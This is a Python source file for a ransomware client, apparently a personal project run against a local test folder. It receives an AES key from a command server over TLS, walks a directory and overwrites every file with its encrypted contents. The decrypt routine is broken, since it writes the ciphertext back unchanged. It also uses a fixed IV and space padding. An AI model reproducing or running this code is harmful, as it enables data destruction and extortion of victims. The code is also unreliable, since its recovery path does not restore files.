import os
import socket
import ssl
from cryptography.hazmat.primitives.ciphers import Cipher,algorithms,modes
from cryptography.hazmat.backends import default_backend
from cryptography.hazmat.primitives import padding



class RansomwareClient:
  def __init__(self,random_key):
    self.key = random_key
    self.iv = b"D\xbb\x03\xac\xb7\xb6\xad\x81\xdf\x86\xdag'\xf4\x00\xe6"
    self.backend = default_backend()


  def itrate_directorty(self,dirpath,actionFunc):
    for dirpath,dirnames,filenames in os.walk(dirpath):
      for filename in filenames:
        filepath = os.path.join(dirpath, filename)
        actionFunc(filepath)
        print (filepath)


  def encrypt_file(self,path):
    plaintext = self.read_file(path)
    encrypted_text = self.encrypt_payload(plaintext)
    self.write_file(path,encrypted_text)


  def decrypt_file(self,path):
      encrypted_text = self.read_file(path)
      plaintext = self.decrypt_cipher(encrypted_text)
      self.write_file(path, encrypted_text)

  
  def read_file(self,path):
    with open(path, "rb") as file:
      plaintext = file.read()
      return plaintext


  def write_file(self,path,content):
    with open(path,"wb") as encrypted_file:
      encrypted_file.write(content)


  def encrypt_payload(self,plain_text):
    cipher = Cipher(algorithms.AES(self.key),modes.CBC(self.iv),backend=self.backend)
    encryptor = cipher.encryptor()
    padded_payload = plain_text+b' '*(16 - len(plain_text)%16)
    ciphertext = encryptor.update(padded_payload)+encryptor.finalize()
    return ciphertext

  
  def decrypt_cipher(self, encrypted_text):
    cipher = Cipher(algorithms.AES(self.key),modes.CBC(self.iv),backend=self.backend)
    decryptor = encryptor = cipher.decryptor()
    plain_text = decryptor.update(encrypted_text)+decryptor.finalize()
    return plain_text



if __name__ == "__main__":
  sock = socket.socket(socket.AF_INET,socket.SOCK_STREAM)
  context = ssl.create_default_context(cafile="server.crt")
  sock = socket.create_connection(("127.0.0.1", 1337))
  ssl_sock = context.wrap_socket(sock, server_hostname="localhost")
  random_key = ssl_sock.recv(1024)
  ransomware = RansomwareClient(random_key)
  ransomware.itrate_directorty("D:/Users/Noam/Downloads/test", actionFunc=ransomware.encrypt_file)
  # ransomware.itrate_directorty("D:/Users/Noam/Downloads/test", actionFunc=ransomware.decrypt_file) to decrypt all files
  